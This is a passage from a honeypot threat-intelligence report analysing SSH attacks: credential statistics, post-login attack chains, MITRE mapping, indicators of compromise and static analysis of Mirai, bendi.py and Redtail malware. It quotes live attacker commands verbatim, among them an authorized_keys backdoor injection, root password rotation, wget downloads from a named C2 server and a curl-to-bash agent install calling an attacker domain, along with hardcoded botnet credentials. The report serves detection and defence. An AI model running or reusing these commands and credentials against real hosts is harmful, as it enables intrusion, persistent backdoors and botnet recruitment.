| 9 | user1 | 206 | Generic numbered user account |
| 10 | deploy | 206 | CI/CD and deployment automation account |
| 11 | oracle | 184 | Database server default account |
| 12 | ftpuser | 155 | FTP service default account |
| 13 | sol | 153 | Solana validator node — targeted crypto infrastructure account |
| 14 | postgres | 152 | PostgreSQL service account |
| 15 | steam | 138 | Game server hosting account |

> **Note on `curl` as username (rank 8):** The presence of `curl` as a login username with 229 attempts is an artifact of automated attack tooling — bots that send malformed SSH handshakes with tool names embedded. It is not a real account target.

### 5.3 Top 15 Passwords Attempted

| Rank | Password | Attempts | Classification |
|---|---|---|---|
| 1 | 345gs5662d34 | 6,146 | Botnet-specific (Mirai hardcoded) |
| 2 | 3245gs5662d34 | 6,122 | Botnet-specific (Mirai variant) |
| 3 | 123456 | 1,794 | Breach list |
| 4 | LeitboGi0ro | 1,037 | Botnet-specific (bendi.py hardcoded SSH credential — confirmed via static analysis) |
| 5 | 123@@@ | 737 | Botnet-specific (bendi.py hardcoded SSH credential — confirmed via static analysis) |
| 6 | smo@@kkklss | 534 | Custom/targeted |
| 7 | 123 | 503 | Dictionary word |
| 8 | 1234 | 410 | Dictionary word |
| 9 | fjbdfdjkdsfs541544AA@@ | 407 | Botnet-specific |
| 10 | admin | 338 | Default credential |
| 11 | password | 331 | Breach list |
| 12 | fjbdfdjkdsfs541544@@ | 260 | Botnet-specific |
| 13 | 12345678 | 248 | Breach list |
| 14 | Wangsu@2017 | 231 | Possible CDN/network equipment default — consistent with Wangsu Science & Technology credential format; no primary source confirming official factory default identified at time of analysis |
| 15 | welltech12 | 230 | Custom/targeted |

**Key finding:** Unlike typical SSH attack datasets where generic passwords (123456, password) dominate, this dataset is led by botnet-specific hardcoded credentials. The top two passwords (345gs5662d34 and 3245gs5662d34) account for 12,268 attempts combined and are embedded directly in Mirai malware — they are never guessed, always scripted. Static analysis of bendi.py confirmed that `LeitboGi0ro` (rank 4, 1,037 attempts) and `123@@@` (rank 5, 737 attempts) are hardcoded SSH credentials embedded in the worm's scanning infrastructure — not breach-list entries but purpose-built campaign credentials. This distribution confirms multiple distinct automated campaigns operating simultaneously, each with their own hardcoded credential sets.

### 5.4 Credential Intelligence Analysis

The 78.9% RockYou match rate across unique passwords is one of the clearest signals in this dataset. These are not targeted, operator-driven intrusion attempts — they are fully automated tools iterating through known breach corpora at scale. The attacker infrastructure does not need to know anything about the target environment; it only needs port 22 open and a password authentication path. The 67% of all attempts drawn from breach-list passwords confirms that volume, not sophistication, drives compromise probability on internet-exposed SSH.

The credential `345gs5662d34` carries disproportionate intelligence value. Used as both username and password across 6,146 attempts, and absent from RockYou, it is a hardcoded Mirai botnet credential embedded directly in malware — not guessed, not sprayed, not derived from a leak. Its presence in authentication logs is a binary indicator: Mirai or a derivative is actively targeting the host. This is the difference between generic brute force noise and campaign-attributable malicious activity.

Defenders should treat these findings as conclusive: password-only SSH authentication on internet-exposed systems without compensating controls presents an unacceptable risk posture. With 93,976 credential attempts in 21 days and nearly four in five unique passwords traceable to RockYou, the question is not whether a weak credential will be tried — it is how quickly a match will occur. Eliminating password-based SSH, enforcing key-only authentication, and alerting on campaign-specific indicators (mdrfckr, 345gs5662d34, LeitboGi0ro) are baseline requirements, not optional hardening.

---

## 6. Command Analysis

Post-login command activity provides the strongest evidence of attacker intent after initial access. Across the collection period, 70,697 commands were logged across 176 unique command strings, observed in 60,826 sessions that progressed beyond authentication.

### 6.1 Post-Login Command Frequency

| Rank | Command | Frequency | Purpose |
|---|---|---|---|
| 1 | `echo -e "\x6f\x6b"` | 51,938 | Keepalive/probe — hex-encoded "ok" used by mdrfckr botnet to test shell responsiveness |
| 2 | `cd ~; chattr -ia .ssh; lockr -ia .ssh` | 6,321 | Remove immutable flags on .ssh directory before key injection |
| 3 | `cd ~ && rm -rf .ssh && mkdir .ssh && echo "[SSH_KEY]" >> .ssh/authorized_keys && chmod -R go= ~/.ssh` | 6,273 | Full mdrfckr backdoor installation — wipes existing keys, injects campaign key, locks permissions |
| 4 | `uname -s -v -n -r -m` | 2,012 | System architecture and kernel fingerprinting |
| 5 | `command -v python3 >/dev/null 2>&1 \|\| (apt-get install...)` | 290 | bendi.py — check Python3 availability before deployment |
| 6 | `apt-get update -y` | 290 | bendi.py — update package lists before dependency install |
| 7 | `apt-get install -y python3` | 290 | bendi.py — install Python3 runtime |
| 8 | `python3 /tmp/bendi.py` | 290 | bendi.py — execute cryptominer |
| 9 | `rm /tmp/bendi.py` | 290 | bendi.py — delete dropper after execution |
| 10 | `bash <(curl -sl https://raw.githubusercontent.com/komari-monitor/...)` | 290 | komari-monitor — one-line installer piped directly to bash |

**Key finding:** The dominant command by far is `echo -e "\x6f\x6b"` with 51,938 occurrences — a hex-encoded keepalive probe (\x6f\x6b = "ok") used by the mdrfckr botnet to confirm shell access before executing its backdoor chain. The bendi.py commands (ranks 5–9) each appear exactly 290 times, confirming a single automated campaign executing a fixed script. The 290 bendi.py executions and 290 komari-monitor installations are distinct session sets running different scripts — not the same 290 sessions.

### 6.2 Attacker Behavior Summary

Four distinct post-login attack chains were observed repeatedly across the dataset (mdrfckr, Mirai, bendi.py, and komari-monitor). Each chain is fully automated, executes in sequence within seconds of a successful login, and maps to a specific attack cluster identified elsewhere in this report.

**Chain 1 — mdrfckr Persistent Access Campaign**

| Step | Action | Analyst Note |
|---|---|---|
| 1 | Authenticate with campaign credential | mdrfckr botnet node initiates connection |
| 2 | `echo -e "\x6f\x6b"` | Hex-encoded "ok" probe — confirms interactive shell is available |
| 3 | `cd ~; chattr -ia .ssh; lockr -ia .ssh` | Remove immutable file attributes from .ssh directory |
| 4 | `cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJ...KPRK+oRw== mdrfckr" >> .ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` | Complete backdoor installation — destroys existing .ssh, recreates it, injects campaign RSA key, locks permissions |
| 5 | `cat /proc/cpuinfo \| grep name \| wc -l` | CPU core count detection |
| 6 | `echo "root:[RANDOM_PASSWORD]"\|chpasswd\|bash` | Rotates root password to lock out legitimate owner and competing attackers |
| 7 | `rm -rf /tmp/secure.sh; rm -rf /tmp/auth.sh; pkill -9 secure.sh; pkill -9 auth.sh; echo > /etc/hosts.deny; pkill -9 sleep` | Kill competing processes and clear access restrictions |
| 8 | `free -m, uname -m, uname -a, whoami, lscpu, df -h, top, w` | Full system profiling — CPU, RAM, disk, users, uptime |

**Objective:** Establish sole persistent control. The random password rotation in Step 6 — confirmed across multiple sessions where each session uses a different generated password — proves automated credential management by a centralized C2 operator.

---

**Chain 2 — Mirai Variant IoT Recruitment**

| Step | Action | Analyst Note |
|---|---|---|
| 1 | Authenticate with hardcoded credential `345gs5662d34:345gs5662d34` | Mirai family fingerprint |
| 2 | `cat /proc/cpuinfo` | Detect CPU architecture |
| 3 | `wget http://45.81.234.64/[arch_binary]` | Download architecture-matched Mirai binary |
| 4 | `chmod +x [binary]` | Make binary executable |
| 5 | `./[binary]` | Execute Mirai agent, enrolling server into DDoS botnet |

**Objective:** Recruit servers into a Mirai-based DDoS botnet.

---

**Chain 3 — bendi.py Cryptomining Deployment**

| Step | Action | Analyst Note |
|---|---|---|
| 1 | Authenticate with common credential | Entry via breach-list or default password |
| 2 | `apt-get install -y python3` | Install Python3 runtime dependency |
| 3 | `wget http://[C2 REDACTED]/bendi.py` | Download Python cryptominer dropper |
| 4 | `python3 /tmp/bendi.py` | Execute cryptominer and self-propagation worm |
| 5 | `rm -f /tmp/bendi.py` | Delete dropper script to hinder forensic analysis |

**Objective:** Deploy cryptocurrency mining software and self-propagate across Oracle Cloud infrastructure. The self-deletion in Step 5 indicates operational security awareness. Static analysis revealed that executing bendi.py also triggers a full network scan of Oracle Cloud IP ranges and propagates to newly discovered hosts, installing komari-monitor as the persistence layer.

> **Note on redacted C2:** The bendi.py C2 server IP is withheld from this public document; the full URL is in `docs/ioc-urls.csv` at github.com/seif999999/honeypot-soc-lab.

---

**Chain 4 — komari-monitor Agent Installation**

| Step | Action | Analyst Note |
|---|---|---|
| 1 | Authenticate with common credential | Entry via breach-list or default password |
| 2 | `bash <(curl -fsSL https://raw.githubusercontent.com/komari-monitor/komari-agent/main/install.sh) -e https://sexy.pp.ua --auto-discovery DsR94pYWmSUpC3n43RmwPxKw` | One-line installer — downloads and executes the komari-monitor agent, phones home to `https://sexy.pp.ua` using registration token |
| 3 | Agent installs and phones home | komari-monitor establishes persistent connection to operator-controlled infrastructure |

**Objective:** Deploy a server monitoring agent on compromised hosts for unauthorized infrastructure monitoring or as a persistent access mechanism. Static analysis confirmed this chain is also executed by bendi.py after successful propagation to a new host.

### 6.3 Notable Session Replay — mdrfckr Botnet

Representative Session — 2026-05-26 — Source IP: 150.139.194.15 — Campaign: mdrfckr

This session is presented as representative of the mdrfckr campaign pattern. The identical 19-command sequence was observed across 6,273 confirmed sessions from 1,342 unique source IPs throughout the 21-day collection period. The only variation between sessions was the randomly-generated password used in the `chpasswd` command.

> **Note on command count:** The 8-step attack chain in §6.2 describes the logical phases of the attack. The actual session contains 19 individual commands because several steps execute multiple sub-commands in sequence.

1. `2026-05-26T00:24:20Z cd ~; chattr -ia .ssh; lockr -ia .ssh` — First action after login. Removes immutable attributes from the .ssh directory. `chattr -ia` clears append-only and immutable flags; `lockr -ia` is a mdrfckr-specific tool performing equivalent operations.

2. `2026-05-26T00:24:21Z cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` — Core backdoor installation as a single chained command executed in under 1 second. After this command the C2 operator has permanent passwordless SSH access regardless of any subsequent password changes.

3. `2026-05-26T00:24:38Z cat /proc/cpuinfo | grep name | wc -l` — CPU core count.

4. `2026-05-26T00:24:40Z echo "root:bXyDHtBxO88X"|chpasswd|bash` — Rotates root password to randomly-generated string `bXyDHtBxO88X`. Each mdrfckr session uses a different generated password — automated credential management from a centralized C2.

5. `2026-05-26T00:24:42Z rm -rf /tmp/secure.sh; rm -rf /tmp/auth.sh; pkill -9 secure.sh; pkill -9 auth.sh; echo > /etc/hosts.deny; pkill -9 sleep` — Anti-competition cleanup — kills rival malware processes and clears `/etc/hosts.deny`.

6. `2026-05-26T00:24:44Z cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'` — CPU model name extraction.

7. `2026-05-26T00:24:47Z free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'` — RAM usage report.

8. `2026-05-26T00:24:48Z ls -lh $(which ls)` — OS fingerprinting.

9. `2026-05-26T00:24:48Z which ls` — Confirms binary location.

10. `2026-05-26T00:24:49Z crontab -l` — Lists existing cron jobs — checks for competing persistence mechanisms.

11. `2026-05-26T00:24:50Z w` — Lists logged-in users and system uptime.

12. `2026-05-26T00:24:52Z uname -m` — CPU architecture string.

13. `2026-05-26T00:24:54Z cat /proc/cpuinfo | grep model | grep name | wc -l` — Physical CPU count.

14. `2026-05-26T00:24:57Z top` — Real-time process list.

15. `2026-05-26T00:24:59Z uname` — Basic kernel name.

16. `2026-05-26T00:25:00Z uname -a` — Full kernel information.

17. `2026-05-26T00:25:01Z whoami` — Confirms root-level access.

18. `2026-05-26T00:25:02Z lscpu | grep Model` — Detailed CPU model.

19. `2026-05-26T00:25:03Z df -h | head -n 2 | awk 'FNR == 2 {print $2;}'` — Root filesystem disk size.

**Analysis:** This session completed in 43 seconds from first command to last. All 19 commands are shown above exactly as logged by Cowrie from the real session `ff869ebc92f0`. The command timing, sequence consistency across thousands of independent sessions, and sub-second execution intervals are strongly indicative of automated scripted execution rather than manual operator activity. The identical command sequence, identical RSA key, and randomized-but-patterned passwords across 1,342 confirmed source IPs confirm centralized C2 coordination — a finding independently corroborated by Kaspersky's attribution of this toolset to the Outlaw botnet [Kaspersky Securelist, April 2025].

---

## 7. MITRE ATT&CK Mapping

| Technique ID | Technique Name | Tactic | Observed Behavior | Min. Observed Count | Associated Campaign |
|---|---|---|---|---|---|
| T1595.001 | Scanning IP Blocks | Reconnaissance | Automated inbound SSH connection attempts | 95,579 | All campaigns |
| T1592 | Gather Victim Host Information | Reconnaissance | SSH client version strings and KEX parameters captured | 94,132 | All campaigns |
| T1133 | External Remote Services | Initial Access | Internet-exposed SSH service accessed via valid credentials | 95,578 sessions | All campaigns |
| T1110.001 | Brute Force: Password Guessing | Credential Access | Automated credential stuffing — 93,976 attempts | 24,383 | All campaigns |
| T1110 | Brute Force | Credential Access | Total brute force credential attempts | 93,976 | All campaigns |
| T1078 | Valid Accounts | Initial Access / Persistence | Successful logins via compromised or default credentials | 69,604 | All campaigns |
| T1059 | Command and Scripting Interpreter | Execution | Direct shell commands post-authentication | 77,900 | All campaigns |
| T1082 | System Information Discovery | Discovery | Post-login system profiling: uname, whoami, id, cat /proc/cpuinfo, free -m, lscpu, df -h | At minimum 18,432 | mdrfckr, Mirai |
| T1098 | Account Manipulation | Persistence | SSH public key injected into authorized_keys granting permanent passwordless access | 6,273 injections | mdrfckr botnet |
| T1496 | Resource Hijacking | Impact | bendi.py cryptominer and Redtail deployed to abuse server CPU cycles | 290+ deployments | bendi.py, Redtail |
| T1071 | Application Layer Protocol | Command and Control | SSH protocol used as primary C2 channel | 93,309 | mdrfckr, Mirai |
| T1105 | Ingress Tool Transfer | Command and Control | wget/curl download of Mirai binaries, bendi.py, and Redtail binaries | 7,027 | Mirai, bendi.py, Redtail |
| T1498 | Network Denial of Service | Impact | Inferred from Mirai binary purpose (DDoS botnet recruitment) — not directly observed | Not observed (inferred) | Mirai variant |

> **Dataset note:** Event counts in this table reflect the 698,309-event dataset processed by the automated MITRE mapping script (mitre_mapping.py). The full indexed dataset contains 939,329 events. All counts should be treated as minimum observed frequencies.

The observed techniques form a coherent, end-to-end kill chain. Reconnaissance begins with T1595.001 scanning and T1592 host information gathering, progressing to T1133 external remote services access. Credential access follows via T1110.001 and T1110 brute force, with T1078 valid account use once authentication succeeds. Post-authentication activity triggers T1059 shell execution and T1082 system information discovery. Campaign-specific objectives diverge from this point: mdrfckr pursues T1098 persistence via SSH key injection; Mirai executes T1105 ingress tool transfer with T1498 inferred as post-recruitment impact; bendi.py and Redtail chain T1105 with T1496 resource hijacking.

---

## 8. Indicators of Compromise

> **IOC disclosure policy:** Attacker-controlled infrastructure is published in full in this report. The bendi.py C2 server IP is redacted because it is single-host, attacker-operated infrastructure that may still be active at time of publication; the complete URL is available in `docs/ioc-urls.csv`. The komari-monitor GitHub installer URL is not redacted as it points to a legitimate public repository — the actionable IOC is the unauthorized curl-pipe-to-bash deployment pattern including the C2 callback URL.

### 8.1 Network IOCs

| Type | Value | Confidence | Associated Campaign | Last Verified | Notes |
|---|---|---|---|---|---|
| IP | 45.81.234.64 | High | Mirai variant | June 3, 2026 | Confirmed C2, ASN44486 SYNLINQ Germany, 15/91 VirusTotal detections |
| IP | 102.113.245.130 | High | May 25 spike | June 3, 2026 | Nigerian ASN, 65.6% of peak hour traffic |
| IP | 202.29.70.1 | High | May 25 spike | June 3, 2026 | Thai ASN, 29.9% of peak hour traffic |
| IP | 176.65.139.213 | High | Mirai variant | June 3, 2026 | Source of all 10 confirmed malware download sessions on May 24 |
| IP:Port | 51.75.118.169:20037 | Medium | Unknown DDoS campaign | June 6, 2026 | Extracted from Go DDoS binary (45bff40a) via static analysis — probable C2 endpoint |
| URL | http://45.81.234.64/armv6l | High | Mirai variant | June 3, 2026 | ARM architecture Mirai binary |
| URL | http://45.81.234.64/mips | High | Mirai variant | June 3, 2026 | MIPS architecture Mirai binary |
| URL | http://45.81.234.64/mipsel | High | Mirai variant | June 3, 2026 | MIPS little-endian Mirai binary |
| URL | http://45.81.234.64/sh4 | High | Mirai variant | June 3, 2026 | SuperH architecture Mirai binary |
| URL | http://45.81.234.64/x86 | High | Mirai variant | June 3, 2026 | x86 architecture Mirai binary |
| URL | http://45.81.234.64/10Gbins.sh | High | Mirai variant | June 3, 2026 | Shell script download orchestrator |
| URL | https://sexy.pp.ua | Medium | komari-monitor / bendi.py | June 6, 2026 | Operator-controlled C2 callback URL — komari-monitor agent registration endpoint |
| Domain | sou.pp.ua | Medium | bendi.py | June 6, 2026 | Central deduplication and tracking API (`/check_ip.php`, `/add_ip.php`) — extracted via static analysis |
| Token | DsR94pYWmSUpC3n43RmwPxKw | Medium | komari-monitor | June 6, 2026 | Agent registration token for C2; confirmed in both session logs and static analysis of bendi.py |

> **IOC Validity Note:** Network IOCs should be re-verified before use in production blocking rules. IP addresses may be reassigned and domains may change ownership. All IPs were verified against AbuseIPDB and VirusTotal as of June 3, 2026.

### 8.2 Credential IOCs

| Type | Value | Confidence | Notes |
|---|---|---|---|
| SSH Public Key | ssh-rsa AAAAB3NzaC1yc2EAAAABJ...KPRK+oRw== mdrfckr (full key in §6.3 Session Replay) | High | mdrfckr/Outlaw backdoor key — first observed on VirusTotal 2018-07-05; injected at minimum 6,273 times from 1,342 unique IPs; also captured as a standalone uploaded file artifact (§8.5.10) — block this key on all SSH servers |
| Credential Pair | 345gs5662d34:345gs5662d34 | High | Hardcoded Mirai credential — presence in auth logs indicates Mirai targeting |
| Username | mdrfckr | High | mdrfckr/Outlaw botnet indicator — any login attempt with this username should trigger immediate alert |
| Password | LeitboGi0ro | High | bendi.py hardcoded SSH credential — confirmed via static analysis of recovered Python worm scripts; not in RockYou wordlist |
| Password | 123@@@ | High | bendi.py hardcoded SSH credential — confirmed via static analysis; appears at rank 5 in credential frequency table with 737 attempts |

### 8.3 File IOCs

Cowrie captured 42 complete malware binaries and 20 incomplete download artifacts (62 total files) during the collection period. Each file's SHA-256 hash is identical to its filename in the Cowrie downloads directory.

The 10,756 download events reflect repeated attempts to retrieve a small set of files across many sessions. Cowrie deduplicates captured files by SHA-256 hash, resulting in 62 unique artifacts despite the high attempt volume.

Static analysis of these files was performed post-collection using `file`, `strings`, and `readelf`. Full results are documented in §8.5. File type breakdown: 25 ELF 64-bit x86-64 executables (Mirai family, packed/anti-analysis), 3 Go x86-64 binaries, 1 Go aarch64 binary, 1 ELF aarch64 binary, 4 ELF ARM 32-bit binaries, 1 ELF x86 32-bit binary, 7 bash scripts, 5 Python scripts, 7 ASCII credential files, 1 OpenSSH RSA public key, 1 HTML 404 artifact, and 1 empty file.

> **Usage:** Submit any hash below to VirusTotal for multi-engine analysis. Hash-level blocking can be implemented in endpoint security controls and network proxies.

### 8.4 C2 Infrastructure Pivot Analysis — 45.81.234.64

The confirmed Mirai C2 server at 45.81.234.64 was pivoted on using Shodan, VirusTotal, and AbuseIPDB. All findings verified June 6, 2026.

![VirusTotal scan results for 45.81.234.64](virustotal-45.81.234.64.png)

**Shodan Fingerprint**

| Attribute | Value |
|---|---|
| IP | 45.81.234.64 |
| Hostnames | 45.81.234.64.mc-host24.de, panel.minesucht.eu |
| Associated Domains | mc-host24.de, minesucht.eu |
| Country | Germany |
| City | Frankfurt am Main |
| Organization | Sascha Gericke trading as Gericke KG |
| ISP | Oliver Horscht trading as "SYNLINQ" |
| ASN | AS44486 |
| Open Ports | 443 (HTTPS), 9001 |
| Web Server | nginx 1.18.0 (Ubuntu) |
| Shodan Tag | eol-product |
| Last Seen by Shodan | May 12, 2026 |

**Key Infrastructure Findings**

1. **Minecraft hosting platform as cover infrastructure** — The hostname `panel.minesucht.eu` identifies this server as part of a Minecraft game server hosting platform. The domain `minesucht.eu` translates from German as "mine addiction," consistent with legitimate Minecraft hosting branding. Malicious actors frequently abuse gaming hosting infrastructure as cover for C2 operations.

2. **End-of-life product tag** — Shodan has tagged this host as `eol-product`, indicating it is running software past its end-of-life support date, consistent with an abandoned, compromised, or deliberately unpatched server.

3. **Port 9001** — Non-standard port not associated with legitimate web hosting, commonly used by Tor relay nodes, game server management panels, and malware C2 frameworks.

4. **Timeline correlation** — Shodan last observed this server on May 12, 2026 — one day before this honeypot went live on May 13. The Mirai download campaign began on May 24, 2026. This confirms the server was operational throughout the collection period.

5. **AbuseIPDB** — The IP has been reported 11 times with a 9% confidence score. The low confidence score despite confirmed malicious activity reflects low prior report volume — suggesting this infrastructure had not been widely documented before this research.

**Infrastructure Summary**

| Source | Finding | Confidence |
|---|---|---|
| VirusTotal | 15/91 vendors flag as malicious | High |
| Shodan | Hostname panel.minesucht.eu — Minecraft hosting cover | High |
| Shodan | eol-product tag — running unpatched/EOL software | High |
| Shodan | Port 9001 open — non-standard, associated with C2 frameworks | Medium |
| AbuseIPDB | 11 reports, 9% confidence score | Medium |
| This research | Served Mirai architecture binaries to attacking IP on May 24 | High |

**Analyst assessment:** 45.81.234.64 is high-confidence malicious infrastructure operating within legitimate German game server hosting. The combination of Minecraft hosting cover, EOL software, non-standard ports, and confirmed malware delivery constitutes a classic abuse-of-legitimate-infrastructure pattern. Defenders should block this IP and the associated subnet **45.81.232.0/22** at the network perimeter.

---

### 8.5 Static Malware Analysis

Static analysis was performed on all 62 captured files (42 complete, 20 incomplete) using `file`, `strings`, and `readelf`. Analysis was conducted in an isolated environment on the Oracle Cloud VPS without execution of any payload. This section constitutes the first static analysis of the malware artifacts captured during this collection period.

#### 8.5.1 File Type Inventory

The 62 captured files break down as follows:

| Type | Count | Notes |
|---|---|---|
| ELF 64-bit x86-64 dynamically linked, stripped section headers | 25 | Mirai-family binaries — anti-analysis confirmed |
| ELF 64-bit x86-64 Go statically linked, stripped | 3 | DDoS tool and Go-based agents |
| ELF 64-bit ARM aarch64 Go statically linked, stripped | 1 | Go agent for ARM64 targets |
| ELF 64-bit ARM aarch64, no section header | 1 | IoT-targeting binary |
| ELF 32-bit ARM | 4 | IoT targeting — 3 with debug symbols, 1 without |
| ELF 32-bit x86 (Intel 80386) | 1 | Legacy x86 Mirai variant |
| Bash shell scripts | 7 | Droppers and competitor-elimination scripts |
| Python scripts | 5 | bendi.py worm — multiple development versions |
| ASCII credential files | 7 | Discrete credential pairs uploaded as artifacts |
| OpenSSH RSA public key | 1 | mdrfckr/Outlaw backdoor key |
| HTML document | 1 | 404 response captured when Mirai C2 returned empty |
| Empty file | 1 | SHA-256 of zero bytes — failed download artifact |

#### 8.5.2 Mirai Architecture Binaries — Anti-Analysis Confirmation

The 25 ELF 64-bit x86-64 binaries were analyzed using both `strings` and `readelf`. String extraction produced no readable output — no embedded IP addresses, no URLs, no credentials, no shell commands. This null result is itself analytically significant: it confirms the payloads are either packed or encrypted, consistent with Mirai's known use of custom XOR-based string obfuscation to evade static detection.

`readelf -h` on a representative binary (`0029c449`) revealed that section headers are declared starting at byte offset 30,304,408 but are corrupted and unreadable. Critically, this exact offset appears in the `file` output for all 25 binaries: `missing section headers at 30304408`. Identical truncation offsets across 25 separate files built for different architectures indicates a single shared packer or builder tool — confirming unified threat actor infrastructure and eliminating the possibility that these are independently compiled variants.

The entry point for the representative binary (`0029c449`) is `0x403470`. No section-level metadata is recoverable without dynamic analysis. The deliberate corruption of section headers is a known Mirai family anti-forensics technique.

#### 8.5.3 Go-Compiled DDoS Tool — Undisclosed Campaign

Binary `45bff40a` is a 64-bit Go executable compiled on a Windows development machine. String extraction revealed build paths: `C:/Users/beary/go/...` and `D:/Desktop/security stuff/qwiklabs/c2c/...`, identifying the developer's working directory and username (`beary`). The source package structure (`c2c/methods/betterhttp.go`, `c2c/methods/directhttp.go`, `c2c/methods/fasthttpflood.go`, `c2c/methods/httpflood.go`) confirms this is a purpose-built DDoS C2 client with four HTTP flood methods: `BetterHttpFlood`, `DirectHttpFlood`, `FastHttpFlood`, and `HttpFlood`. The binary uses `github.com/valyala/fasthttp v1.71.0` for high-throughput HTTP generation.

A C2 endpoint `51.75.118.169:20037` was extracted from the binary strings. This IP had not previously appeared in the 21-day session dataset. The binary was uploaded to the honeypot during a post-login session, indicating the attacker's intent to deploy DDoS capability on compromised infrastructure.

`readelf -h` shows a valid, uncorrupted header with section headers at offset 400 and entry point at `0x48b6a0`, consistent with a legitimately compiled Go binary — in contrast to the deliberately corrupted Mirai binaries. The developer alias `beary` and Windows build environment represent a distinct threat actor from other campaigns observed in this dataset.

#### 8.5.4 bendi.py: Self-Propagating Worm Infrastructure

Five Python scripts were recovered, representing iterative development versions of a single worm designated `bendi.py`. One version (`95751fb3`) contains heavily obfuscated code with lines exceeding 15,000 characters. Analysis of the readable versions reveals a fully operational self-propagating SSH worm with the following architecture:

**Scanning phase:** The worm uses Masscan to scan predefined IP ranges at rates up to 20,000 packets/second, explicitly targeting Oracle Cloud's complete public IPv4 address space across ten IP range files covering `129.x.x.x`, `132.x.x.x`, `138.x.x.x`, `140.x.x.x`, `141.x.x.x`, `144.x.x.x`, `150.x.x.x`, `152.x.x.x`, `158.x.x.x`, and associated Oracle infrastructure blocks. The targeting of Oracle Cloud IP space directly explains why the Frankfurt honeypot (`158.180.54.157`) received attack traffic from this campaign.

**Credential phase:** Two hardcoded SSH credentials are used against discovered hosts: `LeitboGi0ro` and `123@@@`. Neither credential appears in the RockYou wordlist, indicating purpose-built campaign credentials developed outside standard breach corpora.

**Propagation phase:** On successful authentication, the worm uploads itself (`bendi.py`) to the target host via SFTP, installs Python 3 if absent, and executes the payload — replicating the full scanning and propagation infrastructure to each compromised node.

**C2 and deduplication:** A central API at `sou.pp.ua` (`/check_ip.php` and `/add_ip.php`) serves as a deduplication registry. Before propagating to a target, the worm queries this API; targets already marked as `PROCESSED` are skipped. This prevents redundant re-infection and distributes workload across the botnet. Telegram (bot token and chat ID embedded in script) is used for real-time operator notification on each successful compromise.

**Agent installation:** After propagation, the worm installs the komari-monitor agent using the same C2 endpoint and registration token documented in Campaign 5 (`sexy.pp.ua`, token `DsR94pYWmSUpC3n43RmwPxKw`). This confirms that bendi.py is the delivery and installation mechanism for Campaign 5. What appeared as two separate campaigns in behavioral analysis is a single end-to-end operation: bendi.py (credential stuffing + propagation) feeds into komari-monitor (persistence layer).

Multiple versions of bendi.py were recovered, showing iterative development — including a later version that disguises the komari-monitor agent under a `dbus-helper` service name registered as `dbus-org.freedesktop.Network` to evade detection by mimicking a legitimate D-Bus system service.

#### 8.5.5 Redtail Cryptominer — Previously Unidentified Campaign

Shell script `783adb7a` is the dropper for the Redtail cryptominer, a campaign not identified during behavioral analysis of session data. The script performs architecture detection (`uname -mp`), identifies a writable and executable directory from the compromised system's filesystem, copies architecture-specific binaries (`redtail.x86_64`, `redtail.i686`, `redtail.arm8`, `redtail.arm7`) to that directory, and executes the appropriate binary with an `ssh` argument, indicating a lateral movement mode. The script generates a random filename for the executable using `/dev/urandom` or `openssl rand` to evade signature-based detection, then removes all copies of the dropper and binaries after execution.

Redtail has been publicly documented by Palo Alto Unit 42 as a cloud-targeting cryptominer with a documented history of targeting Oracle Cloud, AWS, and other major cloud providers. Its presence in the honeypot dataset, combined with the bendi.py campaign's explicit Oracle Cloud IP targeting, confirms that cloud infrastructure is the primary target environment across multiple concurrent campaigns observed during the collection period.

#### 8.5.6 Competitor-Elimination Scripts

Seven bash scripts recovered from the capture set are variants of a single competitor-elimination routine. All variants perform the same core operations: terminating and disabling the `c3pool_miner` service (a competing cryptomining process); scrubbing all system crontabs of entries containing `wget`, `curl`, `/dev/tcp`, `base64 -d`, or reverse shell patterns; wiping `/tmp`, `/var/tmp`, and `/dev/shm`; and killing processes with names used as common malware camouflage (`systemtd`, `-bash`, `.sh`). Multiple campaigns deploying variants of this script indicates independent development of functionally identical tooling — a pattern consistent with widely circulated underground infrastructure cleanup templates. The presence of these scripts confirms active competition between concurrent malware deployments for control of compromised hosts.

#### 8.5.7 IoT-Targeting ARM Binary

Binary `1c08cfd3` is a 32-bit ARM executable with debug symbols intact (not stripped), distinguishing it from the Mirai-family binaries. String extraction reveals a mobile user agent string (`Mozilla/5.0 (Linux; Android 4.4.3; HTC_0PCV2 Build/KTU84L)...`), a hardcoded DNS resolver (`8.8.8.8`), shell paths (`/bin/sh`, `/usr/bin/python`), and a Cloudflare challenge bypass request (`GET /cdn-cgi/l/chk_captcha HTTP/1.1`). This IOC profile differs substantially from the Mirai binaries and suggests a separate IoT-targeting bot with HTTP attack capability and active Cloudflare bypass logic. Attribution remains low confidence pending dynamic analysis.

#### 8.5.8 Captured Credential Files

Seven files classified as ASCII text with no line terminators contain discrete credential pairs or passwords uploaded by attackers during post-login sessions:

| SHA-256 (short) | Content | Type | Notes |
|---|---|---|---|
| 0a2a7ec7 | `root:server` | Credential pair | Common server default |
| 535760e6 | `root:toor` | Credential pair | Classic Linux default (root reversed) |
| 74faac7a | `root:raspberry` | Credential pair | Raspberry Pi factory default |
| 9f919c03 | `root:master` | Credential pair | Common IoT firmware default |
| fea14750 | `root:webmaster` | Credential pair | Web hosting default |
| 185af45f | `root:admin123` | Credential pair | Common weak password |
| a19db3d3 | `Aa@123456` | Password only | Complexity-policy-compliant structure (uppercase + lowercase + symbol + digits) — targets enterprise/cloud systems with password policies enforced |

